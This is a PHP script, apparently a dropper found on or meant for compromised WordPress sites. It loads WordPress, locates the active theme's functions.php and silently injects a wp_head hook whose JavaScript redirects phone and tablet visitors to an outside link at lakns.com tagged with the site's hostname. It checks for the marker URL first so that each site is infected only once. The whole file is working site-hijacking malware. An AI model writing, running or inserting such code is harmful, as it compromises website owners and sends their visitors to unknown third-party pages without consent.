<!--whTY0wvV-->
<?php

error_reporting(E_ALL);
ini_set('display_errors', 1);

$root = rtrim($_SERVER['DOCUMENT_ROOT'], '/');
$wpLoad = $root . '/wp-load.php';

if (!file_exists($wpLoad)) {
    trigger_error('wp-load.php not found', E_USER_ERROR);
}

require_once $wpLoad;

$theme = get_option('stylesheet');
if (!$theme) {
    trigger_error('Active theme not found', E_USER_ERROR);
}

$functions = $root . '/wp-content/themes/' . $theme . '/functions.php';
if (!file_exists($functions)) {
    trigger_error('functions.php not found', E_USER_ERROR);
}

$host = $_SERVER['HTTP_HOST'] ?? '';
$host = preg_replace('/:\d+$/', '', $host);
$parts = explode('.', $host);
if (count($parts) > 1) {
    array_pop($parts);
}
$var = implode('.', $parts);


$redirectCode =
"<?php\n".
"add_action('wp_head', function () {\n".
"?>\n".
"<script>\n".
"(function(){\n".
"    if (/Android|iPhone|iPad|iPod|BlackBerry|Windows Phone/i.test(navigator.userAgent)) {\n".
"        location.href = \"https://lakns.com/link?z=9557727&var={$var}&ymid={CLICK_ID}\";\n".
"    }\n".
"})();\n".
"</script>\n".
"<?php\n".
"});\n";


$content = file_get_contents($functions);
if ($content === false) {
    trigger_error('Failed to read functions.php', E_USER_ERROR);
}


if (strpos($content, 'lakns.com/link?z=9557727') !== false) {
    exit;
}


if (preg_match('/^<\?php\s*/', $content)) {
    $content = preg_replace('/^<\?php\s*/', $redirectCode, $content, 1);
} else {
    $content = $redirectCode . $content;
}


if (file_put_contents($functions, $content) === false) {
    trigger_error('Failed to write functions.php', E_USER_ERROR);
}